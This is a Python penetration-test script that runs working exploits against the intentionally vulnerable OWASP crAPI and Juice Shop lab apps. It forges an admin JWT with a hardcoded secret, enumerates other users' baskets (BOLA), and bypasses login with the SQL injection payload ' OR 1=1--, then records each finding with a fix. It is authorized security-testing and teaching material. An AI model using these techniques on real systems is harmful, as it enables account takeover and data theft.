"""Manual penetration test of the lab targets: runs the exploits end to end and writes manual.json with
real evidence for the report. Authorized targets only (crAPI and Juice Shop on 10.30.0.0/24).

These are documented teaching vulnerabilities in OWASP crAPI and OWASP Juice Shop. Running them here is
in scope because this project deploys the targets itself.
"""

import base64
import json
import re
import sys
import time
import urllib.error
import urllib.request

CRAPI = __import__("os").environ.get("CRAPI", "http://crapi-web:80")
JUICE = __import__("os").environ.get("JUICE", "http://juice-shop:3000")
findings = []


def req(method, url, body=None, headers=None, timeout=20):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    h.update(headers or {})
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def jwt_parts(tok):
    p = tok.split(".")
    pad = lambda s: s + "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(pad(p[0]))), json.loads(base64.urlsafe_b64decode(pad(p[1])))


def signup_and_login(email, password="Passw0rd!123", name="Pentester"):
    number = str(4000000000 + (abs(hash(email)) % 999999999))  # crAPI requires a unique phone number
    req("POST", f"{CRAPI}/identity/api/auth/signup", {"name": name, "email": email, "number": number, "password": password})
    code, body = req("POST", f"{CRAPI}/identity/api/auth/login", {"email": email, "password": password})
    return json.loads(body).get("token") if code == 200 else None


def t_crapi_jwt():
    """crAPI identity signs JWTs with the hardcoded HMAC secret 'crapi' (from its public source):
    forge an admin token without the password."""
    ts = int(time.time())
    email = f"pt{ts}@lab.test"
    tok = signup_and_login(email)
    if not tok:
        return
    header, payload = jwt_parts(tok)
    import hashlib
    import hmac
    payload2 = dict(payload)
    payload2["sub"] = "admin@example.com"
    enc = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
    signing_input = f"{enc(header)}.{enc(payload2)}".encode()
    sig = base64.urlsafe_b64encode(hmac.new(b"crapi", signing_input, hashlib.sha256).digest()).rstrip(b"=").decode()
    forged = f"{enc(header)}.{enc(payload2)}.{sig}"
    code, body = req("GET", f"{CRAPI}/identity/api/v2/user/dashboard", headers={"Authorization": f"Bearer {forged}"})
    if code == 200 and "admin@example.com" in body:
        findings.append({
            "title": "JWT signed with a guessable secret allows admin impersonation",
            "severity": "critical", "cvss": 9.8, "asset": "identity API (/identity)", "cwe": "CWE-347 Improper Signature Verification",
            "impact": "Any registered user can forge a token for any account, including the admin, and take it over without the password.",
            "steps": ["Register and log in as a normal user to get a valid JWT.",
                      "Change the token's `sub` claim to admin@example.com.",
                      "Re-sign with HMAC-SHA256 and the secret `crapi` (hardcoded in the service).",
                      "Call /identity/api/v2/user/dashboard with the forged token."],
            "evidence": f"Forged token accepted (HTTP 200). Dashboard returned admin account: {body[:160]}",
            "fix": "Sign JWTs with a long random secret from a secrets manager, or use RS256 with a protected key. Never ship a default secret.",
        })


def t_juice_bola():
    """Broken object level authorization in Juice Shop: GET /rest/basket/{id} returns any basket, so a
    logged-in user reads other customers' carts by walking the numeric id."""
    ts = int(time.time())
    email = f"bola{ts}@lab.test"
    req("POST", f"{JUICE}/api/Users/", {"email": email, "password": "Passw0rd!1"})
    code, body = req("POST", f"{JUICE}/rest/user/login", {"email": email, "password": "Passw0rd!1"})
    if code != 200:
        return
    auth = json.loads(body)["authentication"]
    tok, mine = auth["token"], auth.get("bid")
    others = []
    for i in (1, 2, 3):
        c, b = req("GET", f"{JUICE}/rest/basket/{i}", headers={"Authorization": f"Bearer {tok}"})
        if c == 200:
            uid = json.loads(b)["data"].get("UserId")
            if uid is not None:
                others.append((i, uid))
    if others:
        findings.append({
            "title": "Any user can read other customers' shopping baskets (BOLA)",
            "severity": "high", "cvss": 8.1, "asset": "Juice Shop /rest/basket/{id}", "cwe": "CWE-639 Authorization Bypass Through User-Controlled Key",
            "impact": "A logged-in customer reads any other customer's basket, including items and applied coupons, by changing the id in the URL.",
            "steps": ["Register and log in to get a session token and your own basket id.",
                      "Request /rest/basket/1, /rest/basket/2, ... with your token.",
                      "Each returns a basket belonging to a different UserId."],
            "evidence": f"My basket id {mine}; read baskets of other users: " + ", ".join(f"basket {i} -> UserId {u}" for i, u in others),
            "fix": "Check that the basket's owner matches the authenticated user before returning it.",
        })


def t_juice_sqli():
    """Juice Shop login SQL injection: ' OR 1=1-- bypasses authentication as the first user (admin)."""
    code, body = req("POST", f"{JUICE}/rest/user/login", {"email": "' OR 1=1--", "password": "x"})
    if code == 200 and "authentication" in body.lower():
        tok = json.loads(body)["authentication"]["token"]
        _, who = req("GET", f"{JUICE}/rest/user/whoami", headers={"Authorization": f"Bearer {tok}"})
        findings.append({
            "title": "SQL injection in login bypasses authentication (admin takeover)",
            "severity": "critical", "cvss": 9.8, "asset": "Juice Shop /rest/user/login", "cwe": "CWE-89 SQL Injection",
            "impact": "An unauthenticated attacker logs in as the first user (the administrator) with no password, gaining full application access.",
            "steps": ["POST to /rest/user/login with email `' OR 1=1--` and any password.",
                      "The query returns the first row; the app issues that user a session.",
                      "Call /rest/user/whoami to confirm the identity."],
            "evidence": f"Login returned HTTP 200 and a token; whoami: {who[:160]}",
            "fix": "Use parameterized queries or an ORM; never build SQL by string concatenation of user input.",
        })


for t in (t_crapi_jwt, t_juice_bola, t_juice_sqli):
    try:
        t()
    except Exception as e:  # noqa: BLE001
        print(f"{t.__name__}: {e}", file=sys.stderr)

json.dump(findings, open("report/manual.json", "w"), indent=1)
print(f"{len(findings)} manual findings confirmed: " + ", ".join(f['title'][:40] for f in findings))
